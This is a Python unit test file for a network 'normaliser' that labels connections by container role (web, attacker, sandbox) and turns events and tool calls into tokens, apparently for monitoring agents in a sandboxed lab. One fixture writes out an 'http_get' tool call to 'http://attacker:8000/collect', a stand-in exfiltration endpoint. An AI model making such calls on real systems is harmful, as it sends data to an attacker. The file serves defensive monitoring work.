"""Unit tests for normaliser v2.0 role-based network classes (no raw IPs as features)."""
from capture.normaliser import (
    NORMALISER_VERSION,
    classify_net,
    tokenise_event,
    tokenise_toolcall,
)


def test_normaliser_version_is_2_0() -> None:
    assert NORMALISER_VERSION == "2.0"


def test_role_based_network_classes() -> None:
    roles = {"web": "172.18.0.4", "attacker": "172.18.0.2", "sandbox": "172.18.0.3"}
    assert classify_net(dest_ip="172.18.0.4", dest_port=8000, container_roles=roles) == "WEB_ALLOWED"
    assert classify_net(dest_ip="172.18.0.2", dest_port=8000, container_roles=roles) == "ATTACKER_INTERNAL"
    assert classify_net(dest_ip="172.18.0.99", dest_port=9000, container_roles=roles) == "NEW_INTERNAL"
    assert classify_net(dest_ip="8.8.8.8", dest_port=443, container_roles=roles) == "NEW_EXTERNAL"
    assert classify_net(dest_ip="127.0.0.1", dest_port=8000, container_roles=roles) == "LOOPBACK"
    assert classify_net(dest_port=53, container_roles=roles) == "DNS"
    # Role invariance when Docker IPs swap across restarts
    roles_swapped = {"web": "172.18.0.2", "attacker": "172.18.0.5", "sandbox": "172.18.0.3"}
    assert classify_net(dest_ip="172.18.0.5", dest_port=8000, container_roles=roles_swapped) == "ATTACKER_INTERNAL"
    assert classify_net(dest_ip="172.18.0.2", dest_port=8000, container_roles=roles_swapped) == "WEB_ALLOWED"


def test_tokens_never_leak_raw_ips() -> None:
    roles = {"web": "172.18.0.4", "attacker": "172.18.0.2", "sandbox": "172.18.0.3"}
    ev = {"event_type": "connect", "dest_ip": "172.18.0.2", "dest_port": 8000, "comm": "python3"}
    tok = tokenise_event(ev, container_roles=roles)
    assert tok == "connect|OTHER|ATTACKER_INTERNAL|python_child"
    assert "172.18" not in tok
    tc_tok = tokenise_toolcall({"tool": "http_get", "args": {"url": "http://attacker:8000/collect"}}, container_roles=roles)
    assert tc_tok == "TOOL:http_get:OTHER:ATTACKER_INTERNAL"


def test_default_without_roles_is_backward_compatible() -> None:
    assert classify_net(dest_ip="172.18.0.2", dest_port=8000) == "NEW_INTERNAL"
